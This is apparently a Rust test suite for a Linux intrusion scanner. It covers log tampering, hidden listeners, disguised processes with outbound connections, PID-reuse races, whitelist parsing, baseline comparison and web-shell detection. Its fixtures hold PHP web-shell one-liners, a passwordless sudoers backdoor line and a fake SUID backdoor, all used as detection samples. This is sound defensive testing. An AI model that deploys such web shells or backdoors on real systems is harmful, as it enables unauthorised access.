        run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Integrity, ModuleId::AuthLogs]), &|_| {});
    found(&report, "INT-LOG-DEVNULL");
    found(&report, "INT-TIME-BACKWARDS");
    assert_eq!(found(&report, "INT-WTMP").severity, Severity::Medium);
    assert_eq!(found(&report, "AUTH-GROUP-ADD").severity, Severity::Medium);
}

#[test]
fn a_history_thrown_away_is_found_in_every_home_and_named_once() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/passwd",
        "root:x:0:0:root:/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\nsvc:x:1001:1001::/srv/svc:/bin/bash\nalso:x:1002:1002::/home/anna:/bin/bash\n",
    );
    for home in ["home/anna", "srv/svc"] {
        fs::create_dir_all(root.join(home)).expect("mkdir");
        symlink("/dev/null", root.join(home).join(".bash_history")).expect("link");
    }
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::Integrity]), &|_| {});
    let mut paths: Vec<&str> =
        report.findings.iter().filter(|f| f.rule == "INT-LOG-DEVNULL").filter_map(|f| f.path.as_deref()).collect();
    paths.sort_unstable();
    assert_eq!(paths, ["/home/anna/.bash_history", "/srv/svc/.bash_history"]);
    // the level is as before: a history is Medium
    assert!(report.findings.iter().filter(|f| f.rule == "INT-LOG-DEVNULL").all(|f| f.severity == Severity::Medium));
}

#[test]
fn logs_are_read_four_weeks_back_and_no_further() {
    use scanner::modules::common::{log_line_time, recent_lines};
    assert_eq!(Config::default().log_days, 28);
    let reference = jiff::civil::date(2026, 1, 10).at(12, 0, 0, 0);
    assert_eq!(
        log_line_time("Dec 30 10:00:00 h sshd[1]: x", reference).map(|t| t.date().to_string()),
        Some("2025-12-30".into()),
        "old syslog lines get the right year"
    );
    assert!(log_line_time("2026-01-09T10:00:00.123456+01:00 h x", reference).is_some());
    assert!(log_line_time("2026-01-09T10:00:00+0100 h x", reference).is_some());
    let lines = vec![
        "2026-10-01T10:00:00+01:00 h sshd[1]: old",
        "2026-10-29T10:00:00+01:00 h sshd[1]: just inside",
        "Nov 20 10:00:00 h sshd[1]: classic",
        "2026-11-25T10:00:00+01:00 h sshd[1]: newest",
    ];
    let kept = recent_lines(lines, 28, false);
    assert_eq!(kept.len(), 3, "{kept:?}");
    assert!(!kept.iter().any(|l| l.ends_with(": old")));

    // a failed login from five weeks before the newest line is not reported
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/var/log/auth.log",
        "2026-10-15T09:00:00+0100 h su[3]: FAILED SU (to root) oldtimer on pts/0\n2026-11-25T09:00:00+0100 h su[4]: FAILED SU (to root) anna on pts/0\n",
    );
    let report = run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts(&[ModuleId::AuthLogs]), &|_| {});
    let titles: Vec<&str> = report.findings.iter().map(|f| f.title.as_str()).collect();
    assert!(titles.iter().any(|t| t.contains("anna")) && !titles.iter().any(|t| t.contains("oldtimer")), "{titles:?}");
}

#[test]
fn updates_module_is_skipped_for_a_test_root() {
    let dir = tempfile::tempdir().expect("tempdir");
    let report = run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts(&[ModuleId::Updates]), &|_| {});
    assert!(report.notes.iter().any(|n| n.contains("updates")), "{:?}", report.notes);
    assert!(report.findings.is_empty());
}

#[test]
fn whitelist_knows_nvidia_and_wtmpdb() {
    let cfg = Config::default();
    assert!(cfg.is_suid_allowed("/usr/bin/nvidia-modprobe"));
    assert!(cfg.allowed_pam_modules.iter().any(|m| m == "pam_wtmpdb"));
}

// ------------------------------------------------------------ the whole sandbox

#[test]
fn sandbox_self_test_triggers_every_rule() {
    let res = sandbox::run_self_test(&|_| {}).expect("self-test");
    let failed: Vec<&str> = res.checks.iter().filter(|c| !c.passed).map(|c| c.rule.as_str()).collect();
    assert!(failed.is_empty(), "rules that did not fire: {failed:?}");
    assert!(res.report.findings.windows(2).all(|w| w[0].severity >= w[1].severity));
    assert!(
        res.report.findings.iter().all(|f| !f.verify.is_empty() || f.rule.starts_with("EXT-")),
        "every finding should have verification commands"
    );
}

#[test]
fn an_unanswered_call_counts_for_a_program_outside_the_system_folders() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n";
    // state 02: a connection that was requested and not yet answered
    let line = |i: u32, port: u16, remote: &str, inode: u32| {
        let local: SocketAddr = format!("10.0.0.2:{port}").parse().expect("addr");
        let remote: SocketAddr = remote.parse().expect("addr");
        format!(
            "   {i}: {} {} 02 00000000:00000000 00:00000000 00000000  1000        0 {inode} 1 0 100 0 0 10 0\n",
            encode_hex_addr(&local),
            encode_hex_addr(&remote)
        )
    };
    write(
        root,
        "/proc/net/tcp",
        &format!("{hdr}{}{}", line(0, 45000, "93.184.216.34:6667", 901), line(1, 45001, "93.184.216.34:6881", 902)),
    );
    for (pid, name, exe, inode) in
        [(700, "kworkerd", "/home/anna/.cache/.sys/kworkerd", 901), (701, "client", "/usr/bin/client", 902)]
    {
        write(
            root,
            &format!("/proc/{pid}/stat"),
            &format!("{pid} ({name}) S 1 0 0 0 -1 4194560 0 0 0 0 0 0 0 0 20 0 1 0 100\n"),
        );
        write(
            root,
            &format!("/proc/{pid}/status"),
            &format!("Name:\t{name}\nTgid:\t{pid}\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n"),
        );
        write(root, &format!("/proc/{pid}/cmdline"), &format!("{exe}\0"));
        symlink(exe, root.join(format!("proc/{pid}/exe"))).expect("exe");
        fs::create_dir_all(root.join(format!("proc/{pid}/fd"))).expect("fd");
        symlink(format!("socket:[{inode}]"), root.join(format!("proc/{pid}/fd/3"))).expect("sock");
    }
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts(&[ModuleId::NetProc]), &|_| {});
    let out: Vec<_> = report.findings.iter().filter(|f| f.rule == "NET-OUTBOUND-UNUSUAL").collect();
    assert_eq!(out.len(), 1, "{out:?}");
    assert!(out[0].title.ends_with("kworkerd"), "{}", out[0].title);
    assert_eq!(out[0].severity, Severity::Medium);
    assert!(out[0].description.contains("tries to connect"));
}

#[test]
fn each_module_says_how_its_run_went() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/sh\n");
    let sys = SysRoot::new(root);
    let modules = [ModuleId::NetProc, ModuleId::Persistence, ModuleId::FsPerms];
    let report = run_scan(&sys, &Config::default(), &opts(&modules), &|_| {});
    let status: Vec<(&str, &str)> =
        report.module_status.iter().map(|s| (s.module.as_str(), s.outcome.as_str())).collect();
    assert_eq!(status.len(), modules.len(), "{status:?}");
    for (module, outcome) in &status {
        assert!(["complete", "limited"].contains(outcome), "{module}: {outcome}");
        assert!(report.modules.iter().any(|m| m == module), "{module} ran");
    }
    // the process checks say when the processes were read
    assert!(report.processes_read_at.is_some());
    let without = run_scan(&sys, &Config::default(), &opts(&[ModuleId::FsPerms]), &|_| {});
    assert!(without.processes_read_at.is_none());
    // the text report names modules that were limited or failed
    let mut limited = report.clone();
    limited.module_status[0].outcome = "failed".into();
    limited.module_status[1].outcome = "limited".into();
    let text = limited.to_text(false);
    assert!(text.contains(&format!("FAILED:    {}", limited.module_status[0].module)), "{text}");
    assert!(text.contains(&format!("Limited:   {}", limited.module_status[1].module)), "{text}");
}

#[test]
fn a_damaged_record_of_defaults_never_brings_removed_entries_back() {
    use scanner::config_update::{read_record, record_path, update_file, Update};
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("whitelist.toml");
    assert_eq!(update_file(&path).expect("create"), Update::Created);
    // the user removes a default
    let without = fs::read_to_string(&path).expect("read").replace("\"firefox-esr\",", "");
    fs::write(&path, &without).expect("write");
    let gone = |cfg: &Config| !cfg.allowed_listen_processes.iter().any(|p| p == "firefox-esr");
    assert!(gone(&Config::load(&path).expect("load")));
    // the record is damaged: no update, and loading adds nothing
    fs::write(record_path(&path), "[\"half").expect("write");
    assert!(read_record(&path).is_err());
    let why = update_file(&path).expect_err("refused").to_string();
    assert!(why.contains("no defaults were added"), "{why}");
    assert_eq!(fs::read_to_string(&path).expect("read"), without, "the whitelist was not rewritten");
    assert!(gone(&Config::load(&path).expect("load")), "a removed default came back");
    // a record that is too large is not read either
    fs::File::create(record_path(&path)).and_then(|f| f.set_len(scanner::config::MOST_BYTES + 1)).expect("sparse");
    assert!(read_record(&path).is_err());
    // and a whitelist that is too large is refused
    let huge = dir.path().join("huge.toml");
    fs::File::create(&huge).and_then(|f| f.set_len(scanner::config::MOST_BYTES + 1)).expect("sparse");
    assert!(Config::load(&huge).is_err());
}

/// A /proc/net/tcp or tcp6 line for a listening socket on `address` (hex, as the kernel writes it).
fn listening(address_hex: &str, port: u16, inode: u32) -> String {
    format!("header\n   0: {address_hex}:{port:04X} {}:0000 0A 00000000:00000000 00:00000000 00000000     0        0 {inode} 1 0 0\n", if address_hex.len() == 8 { "00000000" } else { "00000000000000000000000000000000" })
}

#[test]
fn a_listener_hidden_on_another_address_or_family_is_not_covered_by_a_visible_one() {
    let any_v4 = "00000000";
    let any_v6 = "00000000000000000000000000000000";
    let mut visible = parse_proc_net(&listening(any_v4, 8080, 1), Proto::Tcp).0;
    visible.extend(parse_proc_net(&listening("0100007F", 22, 2), Proto::Tcp).0);
    let ss = |text: &str| parse_ss_listeners(text);
    // what is visible and shown by both: nothing is missing
    let both = ss("tcp LISTEN 0 128 0.0.0.0:8080 0.0.0.0:*\ntcp LISTEN 0 128 127.0.0.1:22 0.0.0.0:*\n");
    assert!(missing_from_proc(&both, &visible).is_empty());
    // [::]:8080 hidden while 0.0.0.0:8080 shows: the other family
    let family = ss("tcp LISTEN 0 128 0.0.0.0:8080 0.0.0.0:*\ntcp LISTEN 0 128 [::]:8080 [::]:*\n");
    let missing = missing_from_proc(&family, &visible);
    assert_eq!(missing.iter().map(Listener::show).collect::<Vec<_>>(), ["tcp/8080 on [::]"]);
    // the wildcard `ss` writes as * is the IPv6 one
    assert_eq!(missing_from_proc(&ss("tcp LISTEN 0 128 *:8080 *:*\n"), &visible).len(), 1);
    // port 22 on another address than the visible one (sshd on loopback, a hidden one on every address)
    let other = ss("tcp LISTEN 0 128 127.0.0.1:22 0.0.0.0:*\ntcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:*\n");
    assert_eq!(
        missing_from_proc(&other, &visible).iter().map(Listener::show).collect::<Vec<_>>(),
        ["tcp/22 on 0.0.0.0"]
    );
    // the IPv6 table: shown as it is, and an address with an IPv4 inside is that address
    let mut v6 = parse_proc_net(&listening(any_v6, 8443, 3), Proto::Tcp6).0;
    v6.extend(visible.clone());
    let ss6 = ss("tcp LISTEN 0 128 [::]:8443 [::]:*\ntcp LISTEN 0 128 [::ffff:127.0.0.1]:22 [::]:*\n");
    assert!(missing_from_proc(&ss6, &v6).is_empty(), "{:?}", missing_from_proc(&ss6, &v6));
    // an address with a zone, and one that cannot be read, are compared as far as they can be
    let zone = ss("tcp LISTEN 0 128 [fe80::1]%eth0:9000 [::]:*\ntcp LISTEN 0 128 not-an-address:8080 [::]:*\n");
    let missing = missing_from_proc(&zone, &visible);
    assert_eq!(
        missing.iter().map(Listener::show).collect::<Vec<_>>(),
        ["tcp/9000 on [fe80::1]"],
        "8080 is covered by the visible one"
    );
    // UDP is compared by port alone, as before: a socket that connected meanwhile is not hidden
    let udp = parse_proc_net(
        "header\n   0: 0500000A:814D 0100007F:0035 01 00000000:00000000 00:00000000 00000000  1000        0 11 2 0 0\n",
        Proto::Udp,
    )
    .0;
    assert!(missing_from_proc(&ss("udp UNCONN 0 0 0.0.0.0:33101 0.0.0.0:*\n"), &udp).is_empty());
    assert_eq!(missing_from_proc(&ss("udp UNCONN 0 0 [::]:5000 [::]:*\n"), &udp).len(), 1);
}

#[test]
fn the_same_port_on_another_address_stays_hidden_through_the_comparisons() {
    let hidden = |address: &str| Listener::new("tcp", Some(address.parse().expect("ip")), 22);
    let mut looks =
        vec![[hidden("0.0.0.0")].into(), [hidden("0.0.0.0"), hidden("::")].into(), [hidden("0.0.0.0")].into()]
            .into_iter();
    let (stays, passing) = stays_hidden(Duration::ZERO, || looks.next()).expect("looks");
    assert_eq!(stays, [hidden("0.0.0.0")].into());
    assert_eq!(passing, 0);
}

/// A /proc/<pid>/stat line with a start time (field 22).
fn stat_started(pid: u32, started: u64) -> String {
    format!("{pid} (y) S 1 {pid} {pid} 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 {started} 0 0\n")
}

#[test]
fn a_process_replaced_while_it_is_read_is_not_taken_for_the_first() {
    use scanner::procinfo::read_proc_checked;
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    let set_up = |started: u64| {
        write(root, "/proc/88/stat", &stat_started(88, started));
        write(root, "/proc/88/status", "Name:\ty\nTgid:\t88\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\n");
        write(root, "/proc/88/cmdline", "/usr/bin/y\0");
    };
    let sys = SysRoot::new(root);
    set_up(5000);
    // read as it is: the same process at the end as at the start
    let p = read_proc_checked(&sys, 88, || {}).expect("process");
    assert_eq!((p.start_ticks, p.comm.as_str()), (Some(5000), "y"));
    // the process ends and another takes its pid before the end of the reading: nothing is taken
    set_up(5000);
    assert!(read_proc_checked(&sys, 88, || set_up(9000)).is_none(), "another process with the same pid");
    // the process ends: nothing is taken either
    set_up(5000);
    assert!(read_proc_checked(&sys, 88, || fs::remove_file(root.join("proc/88/stat")).expect("remove")).is_none());
    // a process whose start time cannot be read is read as before (nothing to compare)
    write(root, "/proc/88/stat", "88 (y) S 1 88 88 0 -1 0 0 0 0 0 0 0 0 0 20 0 1 0 100\n");
    assert!(read_proc_checked(&sys, 88, || {}).is_some());
    // and a snapshot of the whole system keeps every process that stayed
    set_up(5000);
    assert!(scanner::procinfo::snapshot(&sys).iter().any(|p| p.pid == 88));
}

#[test]
fn later_reads_of_a_process_check_that_it_is_still_the_same_one() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/proc/99/stat", &stat_started(99, 7000));
    write(root, "/proc/99/status", "Name:\ty\nTgid:\t99\nPPid:\t1\nUid:\t1000\t1000\t1000\t1000\nTracerPid:\t0\n");
    write(root, "/proc/99/cgroup", "0::/user.slice/user-1000.slice\n");
    write(root, "/proc/99/environ", "A=1\0B=2\0");
    write(root, "/proc/99/maps", "55d0-55d1 r-xp 00000000 08:01 12 /usr/bin/y\n");
    fs::create_dir_all(root.join("proc/99/fd")).expect("fd");
    symlink("socket:[777]", root.join("proc/99/fd/3")).expect("link");
    symlink("/home/anna/.local/share/keyrings/login.keyring", root.join("proc/99/fd/4")).expect("link");
    let sys = SysRoot::new(root);
    let process = read_proc(&sys, 99).expect("process");
    // the same process: everything reads
    assert!(process.is_still_there(&sys));
    assert!(process.read_file(&sys, "status").is_some_and(|s| s.contains("TracerPid")));
    assert_eq!(process.read_file(&sys, "cgroup").as_deref(), Some("0::/user.slice/user-1000.slice\n"));
    assert_eq!(process.read_file_bytes(&sys, "environ"), Some(b"A=1\0B=2\0".to_vec()));
    assert!(process.read_file_whole(&sys, "maps", 1 << 20).is_some_and(|m| m.starts_with(b"55d0")));
    let mut fds = process.fd_links(&sys);
    fds.sort();
    assert_eq!(fds.len(), 2, "{fds:?}");
    // the pid is reused by another process some time later (with other files): nothing of it is
    // taken for the first
    write(root, "/proc/99/stat", &stat_started(99, 9999));
    write(root, "/proc/99/environ", "SECRET=another\0");
    assert!(!process.is_still_there(&sys));
    assert!(process.read_file(&sys, "status").is_none());
    assert!(process.read_file(&sys, "cgroup").is_none());
    assert!(process.read_file_bytes(&sys, "environ").is_none());
    assert!(process.read_file_whole(&sys, "maps", 1 << 20).is_none());
    assert!(process.fd_links(&sys).is_empty());
    // and the process has ended
    fs::remove_file(root.join("proc/99/stat")).expect("remove");
    assert!(!process.is_still_there(&sys) && process.read_file(&sys, "status").is_none());
    // a process with no start time kept has nothing to compare, and reads as before
    let mut unknown = process.clone();
    unknown.start_ticks = None;
    assert!(unknown.is_still_there(&sys) && unknown.read_file(&sys, "status").is_some());
}

#[test]
fn two_sockets_on_one_address_and_port_are_told_apart_by_their_inode() {
    // sshd's socket (inode 100) is visible; a second one on exactly the same address and port
    // (SO_REUSEPORT, inode 200) is not
    let visible = parse_proc_net(&listening("00000000", 22, 100), Proto::Tcp).0;
    let ss = parse_ss_listeners(
        "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* uid:0 ino:100 sk:1 cgroup:/system.slice/ssh.service <->\n\
         tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* uid:1000 ino:200 sk:2 cgroup:/user.slice <->\n",
    );
    assert_eq!(ss.len(), 2, "two sockets, not one");
    let missing = missing_from_proc(&ss, &visible);
    assert_eq!(missing.iter().map(Listener::show).collect::<Vec<_>>(), ["tcp/22 on 0.0.0.0 (socket 200)"]);
    // the inode decides, not the address: the same socket shown on another address is not hidden
    let moved = parse_ss_listeners("tcp LISTEN 0 128 127.0.0.1:2222 0.0.0.0:* uid:0 ino:100 sk:1\n");
    assert!(missing_from_proc(&moved, &visible).is_empty());
    // UDP: a socket that connected meanwhile keeps its inode, so it is the same socket
    let udp = parse_proc_net(
        "header\n   0: 0500000A:814D 0100007F:0035 01 00000000:00000000 00:00000000 00000000  1000        0 11 2 0 0\n",
        Proto::Udp,
    )
    .0;
    assert!(missing_from_proc(
        &parse_ss_listeners("udp UNCONN 0 0 0.0.0.0:33101 0.0.0.0:* uid:1000 ino:11 sk:3\n"),
        &udp
    )
    .is_empty());
    assert_eq!(
        missing_from_proc(&parse_ss_listeners("udp UNCONN 0 0 0.0.0.0:33101 0.0.0.0:* uid:1000 ino:12 sk:4\n"), &udp)
            .len(),
        1
    );
    // a TCP connection that is not listening does not vouch for a listener with its inode
    let connection = parse_proc_net(
        "header\n   0: 0500000A:115C 42710FCB:01BB 01 00000000:00000000 00:00000000 00000000  1000        0 300 2 0 0\n",
        Proto::Tcp,
    )
    .0;
    assert_eq!(
        missing_from_proc(&parse_ss_listeners("tcp LISTEN 0 1 0.0.0.0:4444 0.0.0.0:* ino:300\n"), &connection).len(),
        1
    );
    // and the same hidden socket stays the same one through the comparisons
    let hidden = missing_from_proc(&ss, &visible);
    let mut looks = vec![hidden.clone(), hidden.clone(), hidden.clone()].into_iter();
    let (stays, passing) = stays_hidden(Duration::ZERO, || looks.next()).expect("looks");
    assert_eq!((stays, passing), (hidden, 0));
}

#[test]
fn on_the_running_system_a_process_without_a_start_time_is_not_taken_for_the_same_one() {
    // our own process, read on the running system: with its start time kept it is the same process;
    // with none kept (as if its stat could not be read) nothing can show that it is
    let sys = SysRoot::live();
    let mut me = read_proc(&sys, std::process::id()).expect("our own process");
    assert!(me.start_ticks.is_some() && me.is_still_there(&sys));
    me.start_ticks = None;
    assert!(!me.is_still_there(&sys), "no start time on the running system means not the same process");
    assert!(me.read_file(&sys, "status").is_none());
}

#[test]
fn a_misspelt_whitelist_key_is_warned_about_and_the_rest_is_used() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("whitelist.toml");
    fs::write(&path, "allowed_ld_preloads = [\"libx\"]\nignore_rules = [\"INT-CLOCK\"]\n").expect("write");
    let (cfg, warnings) = scanner::config::Config::load_checked(&path).expect("load");
    assert_eq!(cfg.ignore_rules, ["INT-CLOCK"]);
    assert_eq!(warnings, [format!("unknown key 'allowed_ld_preloads' in {} is ignored", path.display())]);
    // a whitelist with only known keys gives none
    fs::write(&path, "ignore_rules = [\"INT-CLOCK\"]\n").expect("write");
    assert!(scanner::config::Config::load_checked(&path).expect("load").1.is_empty());
    // and the same for JSON
    let json = dir.path().join("whitelist.json");
    fs::write(&json, "{\"allowed_ld_preloadz\": [], \"ignore_rules\": []}").expect("write");
    assert_eq!(scanner::config::Config::load_checked(&json).expect("load").1.len(), 1);
}

#[test]
fn approved_findings_is_a_known_whitelist_key() {
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("whitelist.toml");
    fs::write(&path, "[[approved_findings]]\nrule = \"PERS-CRON\"\ntitle = \"a cron job\"\n").expect("write");
    let (cfg, warnings) = scanner::config::Config::load_checked(&path).expect("load");
    assert_eq!(cfg.approved_findings.len(), 1);
    assert!(warnings.is_empty(), "{warnings:?}");
    // a misspelt key still warns, next to it
    fs::write(&path, "approved_finding = []\n[[approved_findings]]\nrule = \"PERS-CRON\"\ntitle = \"a\"\n")
        .expect("write");
    assert_eq!(scanner::config::Config::load_checked(&path).expect("load").1.len(), 1);
}

#[test]
fn a_file_name_that_looks_like_evidence_does_not_borrow_a_packaged_files_verdict() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    write(&root, "/etc/sudoers.d/README", "package readme\n");
    suid(&root, "/usr/bin/ping", "ping");
    let sys = SysRoot::new(&root);
    let o = opts(&[ModuleId::FsPerms, ModuleId::Persistence]);
    let mut first = run_scan(&sys, &Config::default(), &o, &|_| {});
    first.generated_at = "2026-01-01 00:00:00 +0000".into();
    let base = dir.path().join("baseline.json");
    Baseline::from_report(&first).save(&base).expect("save");

    // new files whose names carry the words the evidence text is split on; the packaged files they
    // start with are exactly what their packages ship, and apt installed them after the baseline
    write(&root, "/etc/sudoers.d/README sha256 x", "evil ALL=(ALL) NOPASSWD: ALL\n");
    suid(&root, "/usr/bin/ping mode 4755", "backdoor");
    write(&root, "/var/lib/dpkg/info/sudo.md5sums", &format!("{}  etc/sudoers.d/README\n", md5_of("package readme\n")));
    write(&root, "/var/lib/dpkg/info/iputils-ping.md5sums", &format!("{}  usr/bin/ping\n", md5_of("ping")));
    write(
        &root,
        "/var/log/dpkg.log",
        "2026-06-01 10:00:00 upgrade sudo:amd64 1 2\n2026-06-01 10:00:01 upgrade iputils-ping:amd64 1 2\n",
    );

    let o = ScanOptions { baseline_compare: Some(base), ..o };
    let report = run_scan(&sys, &Config::default(), &o, &|_| {});
    let persist =
        report.findings.iter().find(|f| f.rule == "BASE-PERSIST-NEW" && f.evidence.contains("README sha256 x"));
    assert_eq!(persist.expect("new sudoers file").severity, Severity::High);
    let suid = report.findings.iter().find(|f| f.rule == "BASE-SUID-NEW" && f.evidence.contains("ping mode 4755"));
    assert_eq!(suid.expect("new SUID file").severity, Severity::Critical);
}

#[test]
fn more_web_shell_spellings_are_found() {
    use scanner::modules::services::webshell_pattern;
    // 0.40.67 found none of these
    for code in [
        "<?php echo `$_GET['c']`; ?>",
        "<?php print ` $_POST[\"c\"] `; ?>",
        "<?php $f = $_GET['f']; $f($_POST['a']); ?>",
        "<?php $fn ($_REQUEST['x']); ?>",
        "<?php include($_GET['page']); ?>",
        "<?php require_once $_COOKIE['p']; ?>",
        "<?php include_once ( $_GET['p'] ); ?>",
    ] {
        assert!(webshell_pattern(code).is_some(), "{code}");
    }
    for code in [
        "<?php echo htmlspecialchars($_GET['q']); ?>",
        "<?php $this->escape($_GET['q']); ?>",
        "<?php include 'header.php'; $x = trim($_POST['a']); ?>",
        "<?php if (isset($_GET['p'])) { include __DIR__ . '/pages/home.php'; } ?>",
        "<?php echo `date`; ?>",
    ] {
        assert!(webshell_pattern(code).is_none(), "{code}");
    }
}

#[test]
fn php_comments_are_no_web_shell() {
    use scanner::modules::services::webshell_pattern;
    // WordPress's own documentation of WP_REST_Request holds the first; 0.40.68 said Critical
    for code in [
        "<?php\n/**\n * Typically, this is set from `$_GET`.\n */\n",
        "<?php\n/*\n * Values in `$_POST` and `$_REQUEST` are slashed.\n */\n",
        "<?php\n// you must not include $_GET values in the output\n",
        "<?php\n# include $_GET['p'] is never done here\n",
        "<?php /* $f($_POST['x']) */ echo 1; ?>",
        "<?php // `$_GET[c]` ?>\n<p>text</p>",
    ] {
        assert!(webshell_pattern(code).is_none(), "{code}");
    }
    for code in [
        "<?php echo `$_GET[c]`; ?>",
        "<?php $f($_POST['x']); ?>",
        "<?php include($_GET['p']); ?>",
        "<?php // a note\necho `$_GET[c]`; ?>",
        "<?php # a note\n$f($_POST['x']); ?>",
        "<?php /* a note */ include($_GET['p']); ?>",
        "<?php /* a\n note */\ninclude($_GET['p']); ?>",
        // a comment sign inside a string is no comment, and `#[` is an attribute
        "<?php $u = 'http://x'; echo `$_GET[c]`; ?>",
        "<?php $u = \"a // b\"; $f($_POST['x']); ?>",
        "<?php #[Attr]\ninclude($_GET['p']); ?>",
        "<?php #[Attr] include($_GET['p']); ?>",
        // an apostrophe of the page outside `<?php … ?>` starts no string
        "<p>Don't</p><?php echo `$_GET[c]`; ?><p>it's</p>",
        "<?php echo 1; ?><p>Don't</p>\n<?php $f($_POST['x']); ?>",
        // the older forms are read as before, comments and all
        "<?php // eval($_POST['x']);\n",
    ] {
        assert!(webshell_pattern(code).is_some(), "{code}");
    }
}
